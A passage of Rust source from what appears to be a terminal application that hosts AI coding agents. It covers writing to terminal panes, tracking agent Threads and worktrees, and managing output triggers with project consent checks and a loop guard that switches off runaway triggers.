        self.pane_write_in(&self.pane_order(), pane_id, data)
    }

    /// Nothing else is written to a pane while this is held, so what was checked of a prompt is
    /// still so when [`Self::pane_write_in`] writes to it (#994). One lock for every pane, as
    /// `PendingOrigins` has: a write puts its bytes in a queue and does not wait for the program.
    pub fn pane_order(&self) -> MutexGuard<'_, ()> {
        self.pane_order.lock()
    }

    /// [`Self::pane_write_in`], for a line that was let through because of where the pane stands:
    /// refused while the pane is on its way to another window, when that was read from output
    /// older than what the pane has printed (#980).
    pub fn pane_write_now(
        &self,
        order: &MutexGuard<'_, ()>,
        pane_id: &PaneId,
        data: &[u8],
    ) -> anyhow::Result<()> {
        if self.moves.is_held(pane_id) {
            anyhow::bail!("This pane is moving to another window. Nothing was sent; try again.");
        }
        if self.giving.holds(pane_id) {
            anyhow::bail!(
                "The person has just sent this pane a line. Nothing was sent; try again."
            );
        }
        self.pane_write_in(order, pane_id, data)
    }

    /// [`Self::pane_write`], for a caller that holds the order.
    pub fn pane_write_in(
        &self,
        order: &MutexGuard<'_, ()>,
        pane_id: &PaneId,
        data: &[u8],
    ) -> anyhow::Result<()> {
        if self.giving.keep(pane_id, data) {
            return Ok(());
        }
        self.pane_write_given(order, pane_id, data)
    }

    /// [`Self::pane_write_in`], for the one the pane is held for: see
    /// [`crate::ctl::command_line::Giving`].
    pub(crate) fn pane_write_given(
        &self,
        _order: &MutexGuard<'_, ()>,
        pane_id: &PaneId,
        data: &[u8],
    ) -> anyhow::Result<()> {
        if self.moves.keep_typed(pane_id, data) {
            return Ok(());
        }
        let runs = self.note_written(pane_id, data);
        if let Some(result) = self.tmux_cc.write(pane_id.as_str(), data) {
            return Ok(result?);
        }
        // It has to be running to read it (#1006).
        self.agent_pause.go_on(pane_id);
        if runs {
            self.agent_pause.given_a_line(pane_id);
        }
        Ok(self.terminals.write(pane_id, data)?)
    }

    /// Tell the pane's builder what is about to be written to it, and give back whether it runs a
    /// line. Before the write, so that the prompt or command it brings is seen after it.
    fn note_written(&self, pane_id: &PaneId, data: &[u8]) -> bool {
        let runs =
            data.iter().any(|byte| matches!(byte, b'\r' | b'\n')) || crate::ctl::runs_a_line(data);
        if let Some(pane) = self.panes.write().get_mut(pane_id) {
            if runs {
                pane.builder.return_written();
            }
            pane.builder.written(data);
        }
        if let Some(pane) = self.tmux_panes.write().get_mut(pane_id) {
            if runs {
                pane.builder.return_written();
            }
            pane.builder.written(data);
        }
        runs
    }

    /// [`Self::pane_write_now`], for a pane of the person's tmux, if it still stands as `front`
    /// says. tmux checks that and types in one step, and what comes back says which it was.
    pub fn tmux_write_if(
        &self,
        _order: &MutexGuard<'_, ()>,
        pane_id: &PaneId,
        front: &crate::tmux_cc::cards::Front,
        data: &[u8],
    ) -> anyhow::Result<std::sync::mpsc::Receiver<bool>> {
        if self.moves.is_held(pane_id) {
            anyhow::bail!("This pane is moving to another window. Nothing was sent; try again.");
        }
        self.note_written(pane_id, data);
        match self.tmux_cc.write_if(pane_id.as_str(), front, data) {
            Some(result) => Ok(result?),
            None => anyhow::bail!("This pane is not in a tmux session here any more."),
        }
    }

    /// See [`AppState::pane_write`] for why the control-mode host is asked first.
    pub fn pane_resize(&self, pane_id: &PaneId, cols: u16, rows: u16) -> anyhow::Result<()> {
        if let Some(result) = self.tmux_cc.resize(pane_id.as_str(), cols, rows) {
            return Ok(result?);
        }
        Ok(self.terminals.resize(pane_id, cols, rows)?)
    }

    /// See [`AppState::pane_write`] for why the control-mode host is asked first.
    /// Closing a control-mode pane unmaps it and deliberately kills nothing — the
    /// session is tmux's, and it keeps running for the next attach.
    pub fn pane_close(&self, pane_id: &PaneId) -> anyhow::Result<()> {
        if self.tmux_cc.close(pane_id.as_str()) {
            return Ok(());
        }
        self.agent_pause.forget(pane_id);
        Ok(self.terminals.close(pane_id)?)
    }

    /// The pane registry as `list-panes` on the control socket reports it.
    ///
    /// One row per record, each field an observation this process actually made:
    /// the cwd is the builder's (OSC 7 or the spawn request), the title is the last
    /// OSC 0/2 or absent, and `alive` is three-valued because the facts are —
    /// `Some(true)` is a child whose exit would have been delivered here and has not
    /// been, `Some(false)` is an exit this process watched, and `None` is a pane
    /// whose supervisor went away, about which nothing was observed and nothing is
    /// claimed. Collected under one read of the lock so a row is never half of two
    /// moments.
    /// Why closing `pane` from outside would end something, or `None` where Tervin saw
    /// nothing running in it (#557).
    ///
    /// What the window's own close question asks about, from the host's side: a command seen
    /// starting and not ending, an agent Tervin started there, and a shell with no
    /// integration, where nothing seen is not nothing there. A pane whose supervisor was lost
    /// is the last of those. An exited pane ends nothing.
    pub fn ctl_occupied(&self, pane: &PaneId) -> Option<String> {
        let panes = self.panes.read();
        let pane = panes.get(pane)?;
        if pane.exited {
            return None;
        }
        if pane.supervisor_lost.is_some() {
            return Some("Tervin has lost sight of the process in it".to_string());
        }
        if pane.thread_id.is_some() {
            return Some("an agent Tervin started is running in it".to_string());
        }
        if pane.builder.open_block_id().is_some() {
            return Some("a command is running in it".to_string());
        }
        if !pane.builder.reports_commands() {
            return Some(
                "it has no shell integration, so Tervin cannot see whether anything runs in it"
                    .to_string(),
            );
        }
        None
    }

    /// Whether the agent of a Thread waits for an answer of the person's.
    pub(crate) fn waits_for_person(&self, thread: &ThreadId) -> bool {
        self.thread_forms.asked_by(thread)
            || self.rules.pending_requests().iter().any(|request| {
                request.thread_id.as_ref() == Some(thread) && self.holds.is_waiting(&request.id)
            })
    }

    /// What can be said now of the agent of a Thread, for `ctl wait-thread` (#923).
    pub fn ctl_followed(&self, thread: &ThreadId) -> crate::thread_watch::Followed {
        use crate::thread_watch::Followed;
        // Before `threads`: a launch is put there and then taken out of here, so the other order
        // could find it in neither.
        if self.starting.read().contains_key(thread) {
            return Followed::Starting;
        }
        // Taken out of the lock, which a launch waits on.
        let session = self
            .threads
            .read()
            .get(thread)
            .map(|runtime| Arc::clone(&runtime.session));
        if let Some(session) = session {
            let capabilities = session.capabilities();
            return Followed::Live {
                here: session.is_running() || session.accepts_input(),
                held: self.waits_for_person(thread),
                not_reported: if capabilities.tier == tervin_core::Tier::Conversational {
                    // It says "awaiting input" at the end of every turn.
                    &["idle"]
                } else if capabilities.native_permission_bridge.is_usable() {
                    &[]
                } else {
                    &["needs_you"]
                },
            };
        }
        // Seen from its pane by its shell hooks, which say that a prompt was sent and that a
        // turn ended. A pane whose supervisor was lost tells nothing more.
        let Some(pane) = self.pane_agents.pane_for(thread) else {
            return Followed::No;
        };
        match self.panes.read().get(&pane) {
            None => Followed::No,
            Some(pane) if pane.supervisor_lost.is_some() => Followed::Lost,
            Some(pane) => Followed::Live {
                here: !pane.exited,
                held: false,
                not_reported: &["needs_you", "ended"],
            },
        }
    }

    /// The panes sharing a tab with `pane`, itself included, from what the window last said
    /// about where its panes sit (#557). `None` where no window has placed it.
    pub fn ctl_tab_of(&self, pane: &str) -> Option<Vec<String>> {
        let places = self.pane_places.lock();
        places.values().find_map(|window| {
            let tab = window.iter().find(|p| p.pane_id == pane)?.tab;
            Some(
                window
                    .iter()
                    .filter(|p| p.tab == tab)
                    .map(|p| p.pane_id.clone())
                    .collect(),
            )
        })
    }

    /// The files `window` has open and is watching.
    pub fn open_files_of(&self, window: &str) -> Arc<crate::open_files::OpenFiles> {
        let mut all = self.open_files.lock();
        Arc::clone(all.entry(window.to_string()).or_default())
    }

    pub fn ctl_pane_rows(&self) -> Vec<crate::ctl::PaneRow> {
        self.panes
            .read()
            .iter()
            .map(|(id, pane)| crate::ctl::PaneRow {
                id: id.to_string(),
                title: pane.title.clone(),
                cwd: pane.builder.cwd().to_string(),
                alive: if pane.supervisor_lost.is_some() {
                    None
                } else {
                    Some(!pane.exited)
                },
                supervisor_lost: pane.supervisor_lost.clone(),
                window: pane.window.clone(),
                host: pane.builder.host().to_string(),
                unplaced: crate::commands::Unplaced::of(&pane.builder),
                shell: pane.builder.shell().map(str::to_string),
                clear_key: pane.builder.line_clearing().0.map(str::to_string),
                cleared: pane.builder.line_clearing().1,
                taken: pane.builder.line_taken().map(str::to_string),
                names: pane.builder.names(),
            })
            .collect()
    }

    /// The directories outside the open project that path-taking commands accept.
    ///
    /// Read as a snapshot rather than held, because the confinement check
    /// canonicalises each root and that touches the filesystem — doing it under the
    /// registry lock would put a `stat` per Thread in the way of every Thread that
    /// wanted to start.
    pub fn worktree_roots(&self) -> Vec<PathBuf> {
        self.worktrees
            .read()
            .values()
            .map(|w| w.path.clone())
            .collect()
    }

    /// Every worktree Tervin cut, whole, for a caller that needs where in one a Thread works.
    pub fn thread_worktrees(&self) -> Vec<ThreadWorktree> {
        self.worktrees.read().values().cloned().collect()
    }

    /// The worktree a Thread's edits go to, if it has one of its own.
    pub fn thread_worktree(&self, id: &ThreadId) -> Option<ThreadWorktree> {
        self.worktrees.read().get(id).cloned()
    }

    /// Where every Thread this process knows about is working, as one snapshot.
    ///
    /// The two registries answer different halves and neither is enough alone.
    /// [`Self::threads`] holds what is *running* and where it was started;
    /// [`Self::worktrees`] holds the checkouts Tervin cut, including ones kept after
    /// their Thread stopped because there was uncommitted work in them. A snapshot built
    /// from `worktrees` alone would name only the isolated Threads and would have to
    /// guess about every sharing one; a snapshot built from `threads` alone could not
    /// tell a directory Tervin created for one Thread from a directory anybody can write
    /// to, which is the whole difference between the two strengths of claim
    /// [`crate::open_files::attribute`] makes.
    ///
    /// A worktree with no running Thread is included with `running: false` rather than
    /// dropped. "This is the checkout Tervin kept from that Thread, and that Thread has
    /// stopped" is a true and useful sentence; leaving it out would report the file as
    /// unattributable when the tree it is in has a name.
    ///
    /// Taken as a snapshot rather than held, for [`Self::worktree_roots`]'s reason: the
    /// caller canonicalises paths against it, and doing that under the registry locks
    /// would put a `stat` per Thread in the way of every Thread that wanted to start.
    pub fn thread_locations(&self) -> Vec<crate::open_files::ThreadLocation> {
        let names = crate::commands::runtime_display_names(&self.agents.read());
        let named = |runtime_id: &str| {
            names
                .get(runtime_id)
                .cloned()
                .unwrap_or_else(|| runtime_id.to_string())
        };

        let running = self.threads.read();
        let worktrees = self.worktrees.read();
        let mut locations: Vec<crate::open_files::ThreadLocation> = worktrees
            .iter()
            .map(|(id, worktree)| {
                let live = running.get(id);
                // The runtime id from the live Thread where there is one. A kept
                // worktree whose Thread has gone has no adapter to ask, and the branch
                // Tervin cut is what still names it — so the id falls back to the
                // branch's own prefix rather than to a guess at which agent it was.
                let runtime_id = live
                    .map(|r| r.runtime_id.clone())
                    .unwrap_or_else(|| worktree.branch.clone());
                // A running Thread by what it was started as: another agent can have taken
                // its runtime id in the registry since (#133).
                let runtime_name = live
                    .map(|r| r.identity.display_name.clone())
                    .unwrap_or_else(|| named(&runtime_id));
                crate::open_files::ThreadLocation {
                    thread_id: id.to_string(),
                    runtime_name,
                    runtime_id,
                    dir: worktree.path.clone(),
                    branch: Some(worktree.branch.clone()),
                    running: live.is_some(),
                }
            })
            .collect();

        // Then the Threads with no checkout of their own, which are the ones sharing a
        // directory with the user and with each other.
        locations.extend(
            running
                .iter()
                .filter(|(id, _)| !worktrees.contains_key(*id))
                .map(|(id, runtime)| crate::open_files::ThreadLocation {
                    thread_id: id.to_string(),
                    runtime_name: runtime.identity.display_name.clone(),
                    runtime_id: runtime.runtime_id.clone(),
                    dir: runtime.placement.cwd().to_path_buf(),
                    branch: None,
                    running: true,
                }),
        );
        locations
    }

    /// How shell integration reaches a new pane.
    ///
    /// Automatic by default, because a product whose main feature needs manual
    /// setup does not work when it is opened. Persisted so a user who turns it off
    /// stays off.
    pub fn injection_mode(&self) -> shell_integration::InjectionMode {
        match self.store.kv_get(INJECTION_KEY).ok().flatten().as_deref() {
            Some("off") => shell_integration::InjectionMode::Off,
            _ => shell_integration::InjectionMode::Automatic,
        }
    }

    /// Which notifications the user has left switched on.
    ///
    /// Unreadable or absent falls back to all three on, and the direction is the
    /// argument: the failure of defaulting to on is one banner nobody wanted, and the
    /// failure of defaulting to off is a permission request that never announced itself
    /// — which on Claude Code is a five-second window that closes and lets the tool run.
    /// A corrupt row must not be able to silence the one notification that is a question.
    pub fn notification_prefs(&self) -> crate::macos::notify::NotificationPrefs {
        notification_prefs_in(&self.store)
    }

    /// What the user's own shell offers for `line`, with the degradation said once.
    ///
    /// The body of [`crate::commands::shell_complete`], less the Tauri wrapper and the
    /// stored `--help` setting the wrapper reads. It is a method rather than inline
    /// there because "one notice however many keystrokes" is a claim about state, and
    /// the only way to assert it is to hold the state and ask it afterwards.
    ///
    /// `shell_program` is passed rather than read from `$SHELL` for the reason the
    /// layers below give: a test that needs a shell with no driver would otherwise have
    /// to write `$SHELL` into the process environment while other threads are spawning
    /// children off it, which is a data race and not a test.
    ///
    /// The notice is recorded here and not in [`CompletionCache`], which files answers
    /// and knows nothing about what the user has been told; and it is recorded on every
    /// request rather than on the first, because [`Self::notice`] is what makes it once.
    pub fn shell_completions(
        &self,
        shell_program: &str,
        line: &str,
        cwd: &Path,
        help: HelpParsing,
        timeout: Duration,
    ) -> Result<ShellCompletions, CompletionError> {
        let answer = self.completions.complete_as_shell(
            shell_program,
            line,
            cwd,
            &current_search_path(),
            help,
            timeout,
        )?;
        if let Some(undrivable) = &answer.undrivable {
            self.notice(undrivable.notice());
        }
        Ok(answer.completions)
    }

    /// The shell there is no completion driver for, when the user runs one.
    ///
    /// Read by `commands::environment` so Settings can state the degradation to someone
    /// who never opens the completion menu — which is the half of §3.2's criterion the
    /// menu's own sentence cannot meet. Recording as it reads is deliberate: the two
    /// callers say the same sentence, [`Self::notice`] keeps it to one line, and a
    /// reader that had to be paired with a writer at every call site would eventually
    /// be called without one.
    ///
    /// This resolves `$SHELL` rather than observing a completion, and that direction is
    /// the honest one: "there is no driver for nu" is a fact about Tervin's own code and
    /// needs no evidence, while `Supported` still comes only from a listing that
    /// actually arrived. Nothing here upgrades anything.
    ///
    /// **`commands::environment` is called by a great deal more than startup** — every
    /// shell-integration install, every alias reload, every project opened — and this
    /// records unconditionally on each one, which is safe here only because
    /// [`Self::notice`] refuses a string it already holds. The other half of "once" is
    /// the UI's: `startup_notices` is a record and not a queue, so a rail that re-took
    /// every sentence the backend still holds would undo a dismissal on the next press
    /// of any button in Settings. `store.ts`'s `dismissedNotices` is what keeps it
    /// dismissed; nothing is signalled back here, because a user having read a sentence
    /// does not make it untrue.
    pub fn completion_degradation(&self) -> Option<UndrivableShell> {
        let undrivable = completion::completion_shell(&current_search_path()).err()?;
        self.notice(undrivable.notice());
        Some(undrivable)
    }

    /// The trigger set in force, as a snapshot.
    ///
    /// An `Arc` clone rather than a guard, so the caller that is about to scan a chunk
    /// of output holds nothing while it does: a read lock held across a scan would put
    /// every pane's output behind a user editing their triggers.
    pub fn triggers(&self) -> Arc<ActiveTriggers> {
        Arc::clone(&self.triggers.read())
    }

    /// Open a pane's record, matching against the trigger set in force.
    ///
    /// The set is read with the panes held, as [`put_in_force`](Self::put_in_force)
    /// reaches them: read any earlier, a set swapped in between would be handed to every
    /// pane but this one (#475).
    pub fn open_pane(&self, pane_id: PaneId, mut pane: PaneState) {
        let mut panes = self.panes.write();
        pane.builder
            .set_triggers(Arc::clone(&self.triggers.read().compiled));
        panes.insert(pane_id, pane);
    }

    /// A pane's process ended. The record stays, because what it printed is still read, and what
    /// programs put on it goes.
    pub fn end_pane(
        &self,
        pane_id: &PaneId,
        exit_code: Option<i32>,
    ) -> Vec<block_engine::BlockEvent> {
        let events = match self.panes.write().get_mut(pane_id) {
            Some(pane) => {
                pane.exited = true;
                pane.builder.on_session_end(exit_code)
            }
            None => Vec::new(),
        };
        self.screens.pane_gone(pane_id.as_str());
        crate::sidecar::target_gone(self, pane_id.as_str());
        events
    }

    /// Drop a pane's record, and what programs put on it.
    pub fn forget_pane(&self, pane_id: &PaneId) {
        self.panes.write().remove(pane_id);
        crate::past_notices::pane_gone(pane_id);
        self.moves.forget(pane_id);
        self.screens.pane_gone(pane_id.as_str());
        crate::sidecar::target_gone(self, pane_id.as_str());
        // A notice still held for quiet hours would open a pane that is not there.
        crate::macos::notify::program::drop_held(pane_id);
    }

    /// Store a trigger set and put the compiled result in force.
    ///
    /// The order is the guarantee. Written first, so a store that refused the write
    /// leaves the previously compiled set matching output rather than swapping in one
    /// the next launch will not remember — a trigger that fires until Tervin restarts
    /// and then stops is worse than a save that failed and said so.
    ///
    /// Compiling never fails, because [`CompiledTriggers::compile`] does not: a set
    /// with one bad pattern in it is what a set looks like while someone is typing one,
    /// and the right outcome is the rest of it running and the bad one named.
    pub fn save_triggers(&self, triggers: &[Trigger]) -> Result<Arc<ActiveTriggers>, StoreError> {
        let _turn = self.trigger_change.lock();
        let revision = write_triggers(&self.store, triggers)?;
        Ok(self.put_global_in_force(revision, triggers))
    }

    /// [`Self::save_triggers`], only over the stored value `seen` is the revision of, from
    /// [`read_triggers_at`]. `None`, and nothing stored, when another window or process has
    /// saved since: replacing the whole set would drop its edit (#494).
    pub fn save_triggers_over(
        &self,
        seen: &str,
        triggers: &[Trigger],
    ) -> Result<Option<Arc<ActiveTriggers>>, StoreError> {
        let _turn = self.trigger_change.lock();
        let raw = self.store.kv_get(TRIGGERS_KEY)?;
        if trigger_revision(raw.as_deref()) != seen {
            return Ok(None);
        }
        keep_unreadable(&self.store, raw.as_deref())?;
        let json = serde_json::to_string(triggers)?;
        if !self.store.kv_swap(TRIGGERS_KEY, raw.as_deref(), &json)? {
            return Ok(None);
        }
        Ok(Some(self.put_global_in_force(
            trigger_revision(Some(&json)),
            triggers,
        )))
    }

    /// Put the stored set in force here when another process has saved over the one that is,
    /// so a trigger deleted there stops here (#494). A store that cannot be read, or holds a
    /// set that cannot be, leaves what is running.
    pub fn follow_stored_triggers(&self) {
        let _turn = self.trigger_change.lock();
        if let Ok((stored, None, revision)) = read_triggers_at(&self.store) {
            if self.global_triggers.lock().0 != revision {
                self.put_global_in_force(revision, &stored);
            }
        }
    }

    /// Called with [`trigger_change`](Self::trigger_change) held, with the revision `global`
    /// was stored or read at.
    fn put_global_in_force(&self, revision: String, global: &[Trigger]) -> Arc<ActiveTriggers> {
        self.set_global_triggers(revision, Arc::new(global.to_vec()));
        // Composed with the project's, which this call did not touch and must not drop:
        // the user editing their own triggers is not an answer about the directory, and
        // a save that quietly took the project's set out of force would be one.
        let project = self.project_triggers();
        let read = self.triggers().compiled.project.clone();
        self.put_in_force(global, &project, read)
    }

    /// Record on every pane a lost connection was carrying that this window has lost it.
    ///
    /// Answers with the panes it actually marked, which is what has to be told and no
    /// more: a pane closed between the disconnection and this call is one nothing is
    /// drawing, and an event for it would reach a component that does not exist. The
    /// reason is the connection's own and identical across them, because that is what
    /// ended — no pane here was observed doing anything.
    ///
    /// Separate from the emitting half in `commands` so this is drivable without a
    /// window: `tests/daemon_failure_modes.rs` kills a real daemon and reads the result
    /// out of this map, which is a stronger claim than an event having been sent.
    pub fn note_supervisor_lost(&self, lost: &terminal_core::Disconnect) -> Vec<PaneId> {
        let mut panes = self.panes.write();
        lost.panes
            .iter()
            .filter_map(|pane_id| {
                let pane = panes.get_mut(pane_id)?;
                pane.supervisor_lost = Some(lost.reason.clone());
                Some(pane_id.clone())
            })
            .collect()
    }

    /// The project's own triggers, as `.tervin/triggers.toml` was last read.
    pub fn project_triggers(&self) -> Arc<Vec<Trigger>> {
        Arc::clone(&self.project_triggers.read())
    }

    /// Read the open project's `.tervin/triggers.toml` again and put the result in force.
    ///
    /// Called when the project changes and when its directory is answered about, which
    /// are the two moments the set on disk and the set matching output have a reason to
    /// differ: a different project has a different file, and somebody who has just read
    /// a listing and pressed a button should have exactly what they read in force.
    ///
    /// Reading is all this does. Nothing here starts anything — `block-engine`'s
    /// `no_route_here_writes_or_runs_anything` is the check that keeps that true — and
    /// a trigger arriving in the compiled set is not a trigger that may run a command;
    /// see [`AppState::project_consent`].
    pub fn reload_project_triggers(&self) -> Arc<ActiveTriggers> {
        let _turn = self.trigger_change.lock();
        // Resolved once, before it is read, so the files and the key are one directory's.
        let shown = self.project_root();
        let root = std::fs::canonicalize(&shown).unwrap_or(shown);
        // The project's own rules are read at the same moments as its triggers (spec 006 US3).
        crate::project_rules::reload(self, &root);
        let found = block_engine::workspace_dir::discover(&root);
        let project = found.triggers();
        let read = Some(project_read(&root, found.digest));
        // The answer belongs to the directory, and the directory has just been read
        // again; keeping the previous one would answer for bytes nobody looked at.
        *self.project_consent.lock() = None;
        // What is running stays when the stored set cannot be read: a reload is about the
        // project, and an empty set here would stop the user's own until the next save (#494).
        let stored = match read_triggers_at(&self.store) {
            Ok((stored, None, revision)) => {
                let stored = Arc::new(stored);
                self.set_global_triggers(revision, Arc::clone(&stored));
                stored
            }
            _ => Arc::clone(&self.global_triggers.lock().1),
        };
        *self.project_triggers.write() = Arc::new(project.clone());
        self.put_in_force(&stored, &project, read)
    }

    /// Replace the user's own set in force, with [`trigger_change`](Self::trigger_change) held.
    ///
    /// A person turning a trigger on again is the one answer to the loop guard; a save that
    /// only leaves it on, between the trip and the guard's own write, is not.
    fn set_global_triggers(&self, revision: String, global: Arc<Vec<Trigger>>) {
        let before = std::mem::replace(
            &mut *self.global_triggers.lock(),
            (revision, Arc::clone(&global)),
        );
        let mut guard = self.loop_guard.lock();
        for on in global.iter().filter(|t| t.enabled) {
            if before.1.iter().any(|was| was.id == on.id && !was.enabled) {
                guard.remove(&(None, on.id.clone()));
            }
        }
    }

    /// Compile both sets together, swap them in, and hand them to every open pane.
    ///
    /// Called with [`trigger_change`](Self::trigger_change) held.
    fn put_in_force(
        &self,
        global: &[Trigger],
        project: &[Trigger],
        read: Option<ProjectRead>,
    ) -> Arc<ActiveTriggers> {
        let (compiled, problems) = compile_composed(global, project, read);
        let active = Arc::new(ActiveTriggers {
            compiled: Arc::new(compiled),
            problems,
        });
        *self.triggers.write() = Arc::clone(&active);

        // Every pane that is already open, not only the ones spawned after this. A
        // builder scans with the set it was handed, so a pane opened before the edit
        // would otherwise keep firing a trigger the user had just deleted for as long
        // as it stayed open — and there would be no single answer to what is running.
        for pane in self.panes.write().values_mut() {
            pane.builder.set_triggers(Arc::clone(&active.compiled));
        }
        active
    }

    /// What the user has said about the open project's `.tervin/`, for the bytes that
    /// are there now.
    ///
    /// This is the gate on a project trigger's `run` and `start_thread` actions, and it
    /// is asked when one of them is about to be dispatched rather than when the trigger
    /// was loaded. That is the difference between a `git pull` turning a committed
    /// command off within the second and turning it off at the next launch: consent is
    /// recorded against a fingerprint of every file in `.tervin/`, so re-reading the
    /// directory is what notices the rewrite.
    ///
    /// The answer is reused for [`PROJECT_CONSENT_TTL`] because reading it costs that
    /// walk and this is asked on the path a match takes. What the window can cost is
    /// bounded and worth stating: within it, a trigger that was already compiled and
    /// already consented to can still dispatch the command it was consented to. It
    /// cannot dispatch a new one — a rewritten file's triggers are not in force until
    /// [`reload_project_triggers`](Self::reload_project_triggers) reads them, and by
    /// then the answer has gone stale.
    pub fn project_consent(&self) -> Consent {
        let mut cached = self.project_consent.lock();
        if let Some((read_at, answer)) = cached.as_ref() {
            if read_at.elapsed() < PROJECT_CONSENT_TTL {
                return answer.clone();
            }
        }
        let answer = project_consent(&self.store, &self.project_root());
        *cached = Some((Instant::now(), answer.clone()));
        answer
    }

    /// How many answers this process has given about the project stored under `key`.
    pub fn consent_answers(&self, key: &str) -> u64 {
        self.consent_answers.lock().get(key).copied().unwrap_or(0)
    }

    /// Count an answer about the project stored under `key`, once it is written.
    pub fn answered_about(&self, key: &str) {
        *self
            .consent_answers
            .lock()
            .entry(key.to_string())
            .or_insert(0) += 1;
    }

    /// What stands for the project a match's trigger was read from, for the bytes that
    /// were read: not the project open now, which can be another (#491).
    pub fn match_consent(&self, read: &ProjectRead) -> Consent {
        consent_at(&self.store, &read.key, &read.digest)
    }

    /// What stands for a match of a trigger read from `read`, and the count of answers about
    /// that project as it was read, for [`MatchedTrigger::answers`].
    ///
    /// Given only where that project is the one open, its answer covers the files on disk now,
    /// and covers the ones that were read: a set left behind by a project switch acts in
    /// nobody's pane, and one read from other bytes runs nothing (#444, #471, #491). The count
    /// is read first, so an answer given after the read is seen by the write (#470).
    pub fn match_answer(&self, read: &ProjectRead) -> (TriggerConsent, u64) {
        let answers = self.consent_answers(&read.key);
        let open = consent_key(&self.project_root()) == read.key;
        let consent = match self.project_consent() {
            Consent::Given { .. } if open => match self.match_consent(read) {
                Consent::Given { at } => TriggerConsent::Given { at },
                Consent::Stale { at } => TriggerConsent::OtherFiles { at },
                Consent::Unasked => TriggerConsent::Unasked,
            },
            Consent::Stale { at } => TriggerConsent::Stale {
                at,
                was_approved: open && matches!(self.match_consent(read), Consent::Given { .. }),
            },
            Consent::Given { .. } | Consent::Unasked => TriggerConsent::Unasked,
        };
        (consent, answers)
    }

    /// The set in force, the project's triggers in it, and what stands for those: of one
    /// set, so a panel never says of one what is true of another.
    pub fn triggers_and_consent(&self) -> (Arc<ActiveTriggers>, Arc<Vec<Trigger>>, TriggerConsent) {
        let (active, project) = {
            let _turn = self.trigger_change.lock();
            (self.triggers(), self.project_triggers())
        };
        let consent = active
            .compiled
            .project
            .as_ref()
            .map_or(TriggerConsent::Unasked, |read| self.match_answer(read).0);
        (active, project, consent)
    }

    /// Load the project's triggers again where the files on disk are the approved ones and the
    /// set in force was read from others, so an answer given in another window takes effect
    /// here without the project being opened again (#444).
    ///
    /// Reads `.tervin/` only while the stored answer is about other files than the ones loaded.
    pub fn follow_approved_triggers(&self) {
        let Some(read) = self.triggers().compiled.project.clone() else {
            return;
        };
        if matches!(self.match_consent(&read), Consent::Stale { .. })
            && matches!(
                self.match_answer(&read).0,
                TriggerConsent::OtherFiles { .. }
            )
        {
            // As after an answer given in this window: a match still waiting is of a trigger
            // the answer that stands now was not about.
            self.answered_about(&read.key);
            self.reload_project_triggers();
        }
    }

    /// Keep a match that asked to run something, and answer the number it is kept under.
    ///
    /// Searched under a read lock, so a write asking [`Self::match_refusal`] meanwhile does not
    /// wait for the search.
    pub fn note_match(&self, matched: MatchedTrigger) -> usize {
        if let Some(at) = self.matches.read().iter().position(|m| *m == matched) {
            return at;
        }
        let mut matches = self.matches.write();
        matches.push(matched);
        matches.len() - 1
    }

    /// Count one action a trigger is about to carry out: a command written at a pane's
    /// prompt, or a Thread launched.
    ///
    /// Counted where the action happens rather than where the match arrived, because the
    /// renderer holds most matches back (one action per Block, a quiet time after each).
    /// The eleventh within a minute trips the guard, and a tripped trigger is held until a
    /// person turns it on again: the guard only ever turns a trigger off.
    pub fn guard_dispatch(
        &self,
        trigger: &Trigger,
        project: Option<&ProjectRead>,
        now: Instant,
    ) -> LoopGuard {
        let mut guard = self.loop_guard.lock();
        let count = guard.entry(guard_key(trigger, project)).or_default();
        if count.tripped {
            return LoopGuard::Held;
        }
        count
            .recent
            .retain(|at| now.saturating_duration_since(*at) < Duration::from_secs(60));
        count.recent.push_back(now);
        if count.recent.len() <= block_engine::trigger::LOOP_GUARD_PER_MINUTE as usize {
            return LoopGuard::Pass;
        }
        count.tripped = true;
        count.recent.clear();
        let at = tervin_core::now();
        LoopGuard::Tripped {
            at,
            sentence: loop_guard_sentence(trigger, at),
        }
    }

    /// [`Self::guard_dispatch`] for the match kept under `number`, turning the trigger off
    /// when this action trips it. The sentence refusing the action, or `None` to carry it out.
    pub fn count_match_action(&self, number: usize) -> Option<String> {
        let matched = self.matches.read().get(number).cloned()?;
        match self.guard_dispatch(&matched.trigger, matched.project.as_ref(), Instant::now()) {
            LoopGuard::Pass => None,
            LoopGuard::Held => Some(format!(
                "Trigger “{}” was turned off by the loop guard.",
                matched.trigger.name
            )),
            LoopGuard::Tripped { at, sentence } => {
                self.switch_off_tripped(&matched.trigger, at);
                Some(sentence)
            }
        }
    }

    /// Turn off a trigger the loop guard tripped: through the save path for one from
    /// Settings, so it stays off across a restart, and with an audit row either way.
    pub fn switch_off_tripped(&self, trigger: &Trigger, at: tervin_core::Timestamp) {
        let sentence = loop_guard_sentence(trigger, at);
        if let Err(e) = self.store.append_audit(
            None,
            &format!("trigger “{}”", trigger.name),
            "loop guard",
            "decided",
            Some("off"),
            Some("tervin"),
            None,
            None,
            Some(&sentence),
        ) {
            tracing::warn!("the loop guard's audit row was not written: {e}");
        }
        // A project's trigger is its file's, which Tervin does not write: it stays held in
        // this process instead.
        if trigger.source != TriggerSource::Global {
            return;
        }
        // Read again for each try, so a save in between is laid under this one rather
        // than replaced by it (#494). A tripped trigger is held here whether or not this
        // lands, and the refusal saying so is said either way.
        for _ in 0..5 {
            // A person turning it on again since the trip is the answer to it.
            if !self
                .loop_guard
                .lock()
                .get(&guard_key(trigger, None))
                .is_some_and(|c| c.tripped)
            {
                return;
            }
            let Ok((mut stored, None, revision)) = read_triggers_at(&self.store) else {
                return;
            };
            let Some(found) = stored.iter_mut().find(|t| t.id == trigger.id) else {
                return;
            };
            // Off already is the person's choice, and stays theirs.
            if !found.enabled {
                return;
            }
            found.enabled = false;
            found.tripped = Some(at);
            match self.save_triggers_over(&revision, &stored) {
                Ok(Some(_)) => return,
                Ok(None) => continue,
                Err(e) => {
                    tracing::warn!("the loop guard could not store its trigger as off: {e}");
                    return;
                }
            }
        }
    }

    /// Why the match kept under `number` may not do `act` any more, or `None` if it may.
    ///
    /// In memory, because a write asks it on the window's thread: a project's trigger
    /// stops once this process has answered about that project again since the match or
    /// while another project is the open one, and
    /// a trigger from Settings stops once the set in force no longer asks for this under its
    /// id. An answer given by another process is not seen here (#470, #471, #491).
    pub fn match_refusal(&self, number: usize, act: MatchAct) -> Option<String> {
        let Some(matched) = self.matches.read().get(number).cloned() else {
            return Some("Tervin has no record of the trigger match that asked for this.".into());
        };
        let name = &matched.trigger.name;
        let key = guard_key(&matched.trigger, matched.project.as_ref());
        if self.loop_guard.lock().get(&key).is_some_and(|c| c.tripped) {
